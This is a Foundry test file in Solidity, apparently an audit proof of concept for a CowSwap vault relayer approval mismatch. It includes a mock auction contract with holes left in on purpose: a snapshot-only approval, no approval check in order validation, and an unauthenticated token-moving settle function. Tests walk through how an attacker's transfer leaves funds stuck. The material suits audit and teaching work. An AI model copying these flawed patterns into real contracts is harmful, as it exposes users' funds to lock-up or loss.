// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

/**
 * @title ApprovalMismatchPoC
 * @notice Proof of Concept: CowSwap Vault Relayer Approval Mismatch (M-02)
 * 
 * Demonstrates how the vault relayer approval becomes insufficient when
 * the asset balance increases during an auction in GPV2CompatibleAuction.
 * 
 * Vulnerability: _onAuctionStart() approves vault relayer for balance snapshot.
 * If balance increases during auction, approval is insufficient for settlement.
 * 
 * Impact: CowSwap orders fail, auctions stuck, funds trapped.
 */

// Mock ERC20 token
contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor() {
        balanceOf[msg.sender] = 1e24; // 1M tokens
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(allowance[from][msg.sender] >= amount, "ERC20: insufficient allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);
        return true;
    }
}

// Simulates GPV2CompatibleAuction approval behavior
contract AuctionWithApprovalIssue {
    MockERC20 public asset;
    address public vaultRelayer;

    uint256 public auctionStartBalance;
    uint256 public auctionStartApproval;

    event AuctionStarted(uint256 balance, uint256 approval);
    event BalanceIncreased(uint256 newBalance, uint256 approval);

    constructor(address _asset, address _vaultRelayer) {
        asset = MockERC20(_asset);
        vaultRelayer = _vaultRelayer;
    }

    /**
     * @notice Simulates _onAuctionStart() from GPV2CompatibleAuction
     * Approves vault relayer for current balance (snapshot)
     */
    function startAuction() external {
        uint256 currentBalance = asset.balanceOf(address(this));
        
        // VULNERABLE: Approve only current balance (snapshot)
        asset.approve(vaultRelayer, currentBalance);

        auctionStartBalance = currentBalance;
        auctionStartApproval = currentBalance;

        emit AuctionStarted(currentBalance, currentBalance);
    }

    /**
     * @notice Simulates external token transfer to auction contract
     * (permissionless operation that increases balance)
     */
    function receiveTokens(uint256 amount) external {
        asset.transferFrom(msg.sender, address(this), amount);
        
        uint256 newBalance = asset.balanceOf(address(this));
        uint256 currentApproval = asset.allowance(address(this), vaultRelayer);

        emit BalanceIncreased(newBalance, currentApproval);
    }

    /**
     * @notice Simulates isValidSignature validation (MISSING approval check)
     * Returns true if order amount <= balance
     * But MISSING: check if vault relayer approval >= order amount
     */
    function validateOrder(uint256 orderAmount) external view returns (bool) {
        uint256 balance = asset.balanceOf(address(this));

        // Current validation: only checks balance
        if (orderAmount > balance) {
            revert("InsufficientBalance");
        }

        // MISSING: Approval check
        // uint256 approval = asset.allowance(address(this), vaultRelayer);
        // if (orderAmount > approval) {
        //     revert("InsufficientApproval");
        // }

        return true; // ← Returns VALID even if approval is insufficient!
    }

    /**
     * @notice Simulates CowSwap settlement pulling tokens via vault relayer
     * Will fail if vault relayer approval < amount
     */
    function settleOrder(uint256 orderAmount, address solver) external returns (bool) {
        uint256 approval = asset.allowance(address(this), vaultRelayer);

        // This is what CowSwap does internally:
        // vault.transferFrom(auction, solver, orderAmount)
        // Which requires approval >= orderAmount

        require(approval >= orderAmount, "Insufficient approval for vault relayer");

        // Simulate the transfer
        asset.transfer(solver, orderAmount);

        return true;
    }
}

contract ApprovalMismatchTest is Test {
    MockERC20 private usdc;
    AuctionWithApprovalIssue private auction;
    address private vaultRelayer = makeAddr("vaultRelayer");
    address private attacker = makeAddr("attacker");
    address private solver = makeAddr("solver");

    function setUp() public {
        // Deploy mock USDC
        usdc = new MockERC20();

        // Deploy auction contract
        auction = new AuctionWithApprovalIssue(address(usdc), vaultRelayer);

        // Setup: Give auction initial balance
        uint256 initialAmount = 1000e6; // 1000 USDC
        usdc.transfer(address(auction), initialAmount);

        // Give attacker tokens to send
        usdc.transfer(attacker, 500e6);
    }

    /**
     * @notice Demonstrates the core vulnerability
     * 
     * 1. Auction starts with 1000 USDC, approved to vault relayer
     * 2. Attacker sends 500 USDC externally
     * 3. Balance: 1500 USDC, Approval: 1000 USDC (mismatch!)
     * 4. Order for 1200 USDC passes validation but fails settlement
     */
    function testApprovalMismatchVulnerability() public {
        // Step 1: Auction starts with 1000 USDC
        uint256 initialBalance = usdc.balanceOf(address(auction));
        assertEq(initialBalance, 1000e6, "Initial balance should be 1000 USDC");

        auction.startAuction();

        uint256 approvalAfterStart = usdc.allowance(address(auction), vaultRelayer);
        assertEq(approvalAfterStart, 1000e6, "Approval should be 1000 USDC");

        emit log("✓ Step 1: Auction started with 1000 USDC balance, 1000 USDC approval");

        // Step 2: Attacker sends 500 USDC directly to auction
        vm.prank(attacker);
        usdc.transfer(address(auction), 500e6);

        uint256 balanceAfterTransfer = usdc.balanceOf(address(auction));
        uint256 approvalAfterTransfer = usdc.allowance(address(auction), vaultRelayer);

        assertEq(balanceAfterTransfer, 1500e6, "Balance should now be 1500 USDC");
        assertEq(
            approvalAfterTransfer,
            1000e6,
            "Approval should STILL be 1000 USDC (not updated)"
        );

        emit log("✓ Step 2: Attacker sends 500 USDC");
        emit log_named_uint("  Balance: 1000 → 1500 USDC", balanceAfterTransfer);
        emit log_named_uint("  Approval: (unchanged) 1000 USDC", approvalAfterTransfer);

        // Step 3: Order arrives for 1200 USDC
        uint256 orderAmount = 1200e6;

        // isValidSignature validation (MISSING approval check)
        bool isValid = auction.validateOrder(orderAmount);
        assertTrue(isValid, "Order should pass validation (1200 <= 1500 balance)");

        emit log("✓ Step 3: CowSwap order for 1200 USDC arrives");
        emit log("  isValidSignature passes (1200 <= 1500 balance)");
        emit log("  But approval only 1000 USDC! ← MISSING CHECK");

        // Step 4: CowSwap settlement attempts to pull tokens
        // This should fail because approval (1000) < orderAmount (1200)
        vm.expectRevert("Insufficient approval for vault relayer");
        auction.settleOrder(orderAmount, solver);

        emit log("✗ Step 4: Settlement FAILS");
        emit log("  vault.transferFrom(auction, solver, 1200)");
        emit log("  Error: approval 1000 < orderAmount 1200");

        // Verify funds are stuck
        uint256 balanceAfterFailure = usdc.balanceOf(address(auction));
        assertEq(balanceAfterFailure, 1500e6, "Funds should still be in auction (stuck)");

        emit log("");
        emit log("=== VULNERABILITY CONFIRMED ===");
        emit log("Approval mismatch causes settlement failure");
        emit log("1500 USDC trapped in contract");
    }

    /**
     * @notice Shows the approval validation is missing
     * 
     * validateOrder() checks balance but NOT approval
     * This is the root cause of the vulnerability
     */
    function testMissingApprovalValidation() public {
        auction.startAuction();

        // Setup: Balance increases to 1500, approval stays at 1000
        vm.prank(attacker);
        usdc.transfer(address(auction), 500e6);

        // Order for 1200 USDC
        uint256 orderAmount = 1200e6;

        // validateOrder() returns true (missing approval check)
        bool isValid = auction.validateOrder(orderAmount);
        assertTrue(isValid, "Validation passes but should check approval");

        // But actual approval is only 1000
        uint256 actualApproval = usdc.allowance(address(auction), vaultRelayer);
        assertLt(
            actualApproval,
            orderAmount,
            "Approval is insufficient but validation didn't catch it"
        );

        emit log("MISSING VALIDATION: No check for vault relayer approval");
        emit log_named_uint("Order amount", orderAmount);
        emit log_named_uint("Actual approval", actualApproval);
        emit log("Result: isValidSignature returns true, settlement fails");
    }

    /**
     * @notice Shows the fix: Adding approval validation
     */
    function testApprovalValidationFix() public {
        auction.startAuction();

        vm.prank(attacker);
        usdc.transfer(address(auction), 500e6);

        uint256 orderAmount = 1200e6;
        uint256 balance = usdc.balanceOf(address(auction));
        uint256 approval = usdc.allowance(address(auction), vaultRelayer);

        // CORRECT validation (what should happen):
        bool balanceOk = orderAmount <= balance;
        bool approvalOk = orderAmount <= approval; // ← This was missing!

        emit log("FIXED VALIDATION:");
        emit log_named_uint("Order amount", orderAmount);
        emit log_named_uint("Balance check", balanceOk ? 1 : 0);
        emit log_named_uint("Approval check", approvalOk ? 1 : 0);

        if (!approvalOk) {
            emit log("Result: isValidSignature should return INVALID (insufficient approval)");
        }

        // Assert that the fix would catch the issue
        assertFalse(approvalOk, "Approval check should fail");
    }

    /**
     * @notice Shows impact: funds trapped in contract
     */
    function testFundsTrappedinContract() public {
        // Initial state
        uint256 initialBalance = usdc.balanceOf(address(auction));

        // Start auction
        auction.startAuction();

        // Balance increases (external transfer)
        vm.prank(attacker);
        usdc.transfer(address(auction), 500e6);

        uint256 balanceBeforeFailed = usdc.balanceOf(address(auction));

        // Settlement fails
        vm.expectRevert("Insufficient approval for vault relayer");
        auction.settleOrder(1200e6, solver);

        // Balance unchanged (funds stuck)
        uint256 balanceAfterFailed = usdc.balanceOf(address(auction));

        assertEq(
            balanceBeforeFailed,
            balanceAfterFailed,
            "Balance should be unchanged after failed settlement"
        );

        emit log("IMPACT: Funds Trapped");
        emit log_named_uint("Funds stuck in contract (USDC)", balanceAfterFailed);
        emit log("Recovery requires: Manual emergency withdrawal or auction timeout");
    }
}
